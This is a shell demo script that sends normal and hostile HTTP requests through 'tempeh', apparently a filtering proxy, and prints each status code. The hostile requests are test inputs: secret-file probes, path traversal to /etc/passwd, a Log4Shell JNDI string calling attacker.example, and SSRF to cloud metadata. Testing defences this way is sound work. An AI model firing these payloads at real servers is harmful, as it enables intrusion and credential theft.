#!/bin/sh
# Sends a mix of normal and malicious requests through tempeh and prints
# the status code of each. Usage: scripts/demo.sh [http://localhost:8080]
set -u
BASE=${1:-http://localhost:8080}
CHROME='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36'

req() { # label, curl args...
  label=$1; shift
  code=$(curl -s -o /dev/null -w '%{http_code}' --max-time 20 "$@")
  printf '%-44s %s\n' "$label" "$code"
}

req "browser: home page"            -A "$CHROME" -H 'Accept-Language: en' "$BASE/"
req "browser: api"                  -A "$CHROME" -H 'Accept-Language: en' "$BASE/api/items"
req "curl: home page"               "$BASE/"
req "probe: /.env"                  -A "$CHROME" "$BASE/.env"
req "probe: /.git/config (encoded)" -A "$CHROME" "$BASE/%2egit/config"
req "scanner: sqlmap user-agent"    -A 'sqlmap/1.8.2#stable (https://sqlmap.org)' "$BASE/"
req "sigma: path traversal"         -A "$CHROME" "$BASE/download?file=..%2F..%2F..%2Fetc%2Fpasswd"
req "sigma: log4shell in user-agent" -A '${jndi:ldap://attacker.example/a}' "$BASE/"
req "sigma: SSRF to cloud metadata" -A "$CHROME" "$BASE/fetch?url=http://169.254.169.254/latest/meta-data/"
req "AI crawler (shadow rule)"      -A 'Mozilla/5.0 (compatible; GPTBot/1.2; +https://openai.com/gptbot)' "$BASE/"
